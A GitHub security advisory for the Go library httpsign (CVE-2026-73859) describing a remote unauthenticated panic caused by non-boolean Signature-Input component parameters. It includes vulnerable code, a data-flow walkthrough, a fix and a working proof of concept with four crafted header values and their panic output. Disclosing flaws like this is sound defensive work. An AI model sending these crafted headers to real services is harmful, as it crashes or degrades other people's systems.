---
id: "ghsa-6wwm-chj6-h3p2"
title: "GHSA-6wwm-chj6-h3p2: httpsign: Remote unauthenticated panic in VerifyRequest/VerifyResponse via crafted Signature-Input component parameters"
aliases:
  - "GHSA-6wwm-chj6-h3p2"
  - "CVE-2026-73859"
order: 79738790
ghsa:
  id: "GHSA-6wwm-chj6-h3p2"
  severity: "HIGH"
  published: "2026-12-09T19:24:51Z"
  modified: "2026-12-09T19:24:51Z"
  ecosystems:
    - "Go"
  packages:
    - "github.com/yaronf/httpsign"
  cwes:
    - "CWE-20"
    - "CWE-248"
    - "CWE-704"
---

# GHSA-6wwm-chj6-h3p2: httpsign: Remote unauthenticated panic in VerifyRequest/VerifyResponse via crafted Signature-Input component parameters

| Field | Value |
| --- | --- |
| Advisory | GHSA-6wwm-chj6-h3p2 |
| Aliases | CVE-2026-73859 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` |
| Weaknesses | [CWE-20](https://cwe.mitre.org/data/definitions/20.html), [CWE-248](https://cwe.mitre.org/data/definitions/248.html), [CWE-704](https://cwe.mitre.org/data/definitions/704.html) |
| Published | 2026-12-09T19:24:51Z |
| Modified | 2026-12-09T19:24:51Z |
| Reviewed by GitHub | 2026-12-09T19:24:51Z |
| Published by NVD | 2026-12-08T19:19:05Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| Go | github.com/yaronf/httpsign | introduced 0, fixed 0.5.2 | \<= 0.5.1 |

## Details

##### Summary
`httpsign` parses the client-supplied `Signature-Input` header as an RFC 8941 inner list and later iterates the attacker's component list to build the signature base. Several `field` accessors (`associatedRequest`, `structuredField`, `binarySequence`, `trailer`, `optional`) perform unchecked `v.(bool)` type assertions on component parameters. Because RFC 8941 permits any bare-item type as a parameter value, a single crafted component such as `"x";req=1` causes an `interface conversion` panic inside `VerifyRequest`/`VerifyResponse` before any cryptographic check is reached. A remote, unauthenticated attacker can crash any process that calls these functions outside a panic-recovering goroutine — including the library's own `Client`.

##### Details
**Affected versions:** `<= v0.5.1` (latest at time of writing).

`verifyMessage` receives the parsed attacker-controlled component list in `psiSig.fields` and passes it directly to `generateSignatureBase` after only a coverage check (`contains`, which uses the safe comma-ok `field.name()`) and outer-parameter policy checks:

`signatures.go` (around lines 648–662):
```go
func verifyMessage(config VerifyConfig, verifier Verifier, message, assocMessage *parsedMessage,
    fields Fields, wantSigRaw []byte, psiSig *psiSignature) (string, error) {
    filtered := filterOptionalFields(fields, message, assocMessage)
    if !(psiSig.fields.contains(&filtered)) {
        return "", fmt.Errorf("actual signature does not cover all required fields")
    }
    err := applyVerificationPolicy(*message, psiSig, config)
    ...
    signatureBase, err := generateSignatureBase(message, assocMessage, psiSig.fields, psiSig.origSigParams)
```

`generateSignatureBase` then calls `c.associatedRequest()` on every attacker-supplied component (`signatures.go` line ~117), and `generateFieldValues` calls `f.structuredField()`, `f.binarySequence()`, `f.trailer()` on header components (`signatures.go` line ~150). These accessors are defined in `fields.go` (lines 214–237) and all assert `bool` without a comma-ok:

```go
func (f field) structuredField() bool {
    v, ok := f.Params.Get("sf")
    return ok && v.(bool)
}

func (f field) binarySequence() bool {
    v, ok := f.Params.Get("bs")
    return ok && v.(bool)
}

func (f field) trailer() bool {
    v, ok := f.Params.Get("tr")
    return ok && v.(bool)
}

func (f field) optional() bool {
    v, ok := f.Params.Get("optional")
    return ok && v.(bool)
}

func (f field) associatedRequest() bool {
    v, ok := f.Params.Get("req")
    return ok && v.(bool)
}
```

`parseSignatureInput` (`signatures.go` lines 874–902) uses `httpsfv.UnmarshalDictionary`, which faithfully decodes any RFC 8941 bare-item — integer, string, token, byte-sequence — as the parameter value. Nothing on the verify path validates the parameter types before the assertions fire. (`applyFieldConstraints` exists but is only called from the sign path.)

**Data flow to panic:**
1. Attacker sends `Signature-Input: sig1=("@method" "x";req=1);created=<now>` and any `Signature: sig1=:AAAA:`.
2. `extractSignatureFields` → `parseSignatureInput` decodes the inner list; the second item is stored as a `field` whose `req` param has value `int64(1)`.
3. `psiSig.fields.contains(&filtered)` passes because the verifier's required components (e.g. `"@method"`) are present.
4. `applyVerificationPolicy` passes because `created` is fresh (default policy).
5. `generateSignatureBase` iterates `psiSig.fields`; on the second item it calls `c.associatedRequest()` → `v.(bool)` on `int64(1)` → **panic: interface conversion: interface {} is int64, not bool**.

The panic occurs before `verifySignature`, so no key knowledge is required.

Note: earlier versions of the library additionally panicked on non-string component *values* (e.g. an integer item `123`) via `headerName()`/`dictHeader()`. Those were hardened with comma-ok assertions, but the boolean-flag accessors listed above were not, so the same vulnerability class remains reachable in v0.5.1.

##### PoC
```
go mod init poc
go get github.com/yaronf/httpsign@v0.5.1
go run .
```

```go
package main

import (
        "bytes"
        "fmt"
        "net/http"
        "runtime/debug"
        "time"

        "github.com/yaronf/httpsign"
)

func main() {
        key := bytes.Repeat([]byte("k"), 64)
        verifier, err := httpsign.NewHMACSHA256Verifier(key, nil,
                httpsign.Headers("@method")) // require @method to be covered (typical)
        if err != nil {
                panic(err)
        }

        now := time.Now().Unix()

        vectors := []struct {
                name  string
                sigIn string
        }{
                {
                        "non-bool 'req' param -> associatedRequest() v.(bool) panic",
                        fmt.Sprintf(`sig1=("@method" "x";req=1);created=%d`, now),
                },
                {
                        "non-bool 'sf' param -> structuredField() v.(bool) panic",
                        fmt.Sprintf(`sig1=("@method" "host";sf="y");created=%d`, now),
                },
                {
                        "non-bool 'bs' param -> binarySequence() v.(bool) panic",
                        fmt.Sprintf(`sig1=("@method" "host";bs=0);created=%d`, now),
                },
                {
                        "non-bool 'tr' param -> trailer() v.(bool) panic",
                        fmt.Sprintf(`sig1=("@method" "host";tr=*x*);created=%d`, now),
                },
        }

        for _, v := range vectors {
                req, _ := http.NewRequest("GET", "http://example.com/", nil)
                req.Header.Set("Host", "example.com")
                req.Header.Set("Signature-Input", v.sigIn)
                req.Header.Set("Signature", "sig1=:QUFBQQ==:") // never reaches crypto verify

                fmt.Printf("--- vector: %s\n", v.name)
                fmt.Printf("    Signature-Input: %s\n", v.sigIn)
                func() {
                        defer func() {
                                if r := recover(); r != nil {
                                        fmt.Printf("    PANIC: %v\n", r)
                                        _ = debug.Stack()
                                }
                        }()
                        err := httpsign.VerifyRequest("sig1", *verifier, req)
                        fmt.Printf("    no panic; err=%v\n", err)
                }()
        }
}
```

Expected output (v0.5.1):
```
--- vector: non-bool 'req' param -> associatedRequest() v.(bool) panic
    Signature-Input: sig1=("@method" "x";req=1);created=1783103995
    PANIC: interface conversion: interface {} is int64, not bool
--- vector: non-bool 'sf' param -> structuredField() v.(bool) panic
    Signature-Input: sig1=("@method" "host";sf="y");created=1783103995
    PANIC: interface conversion: interface {} is string, not bool
--- vector: non-bool 'bs' param -> binarySequence() v.(bool) panic
    Signature-Input: sig1=("@method" "host";bs=0);created=1783103995
    PANIC: interface conversion: interface {} is int64, not bool
--- vector: non-bool 'tr' param -> trailer() v.(bool) panic
    Signature-Input: sig1=("@method" "host";tr=*x*);created=1783103995
    PANIC: interface conversion: interface {} is httpsfv.Token, not bool
```

##### Impact
Any application that verifies HTTP Message Signatures with this library is affected:

- **Server side** (`VerifyRequest`, `WrapHandler` in `handler.go`): a single unauthenticated HTTP request triggers the panic. Under `net/http`'s default server the panic is recovered per-connection, resulting in an abrupt connection reset and a stack trace logged to stderr on every request (log-flooding / degraded service). Any deployment that calls `VerifyRequest` outside `net/http`'s per-request recovery — custom servers, gRPC/Connect interceptors, message-queue consumers, CLI verifiers — will terminate the process.
- **Client side** (`Client.Do` → `verifyClientResponse` → `VerifyResponse`, `client.go` line ~96): there is no `recover()`, so a malicious or compromised upstream server can crash the client process outright with a single crafted response.

Preconditions are minimal: the attacker only needs to know (or guess) the signature label and include the verifier's required components alongside the poison component with a fresh `created` timestamp. No signing key or valid signature is required, since the panic fires before `verifySignature`.

**Suggested fix:** use the two-value form for every type assertion in `fields.go` (`v, ok := p.(bool); return ok && v`), matching the pattern already applied to `headerName()`/`dictHeader()`/`queryParam()`.

## References

- WEB: <https://github.com/yaronf/httpsign/security/advisories/GHSA-6wwm-chj6-h3p2>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-73859>
- WEB: <https://github.com/yaronf/httpsign/commit/55dde1a28a1b9d2fc9334f6c93d8e30cee2ac0de>
- PACKAGE: <https://github.com/yaronf/httpsign>
- WEB: <https://github.com/yaronf/httpsign/releases/tag/v0.5.2>
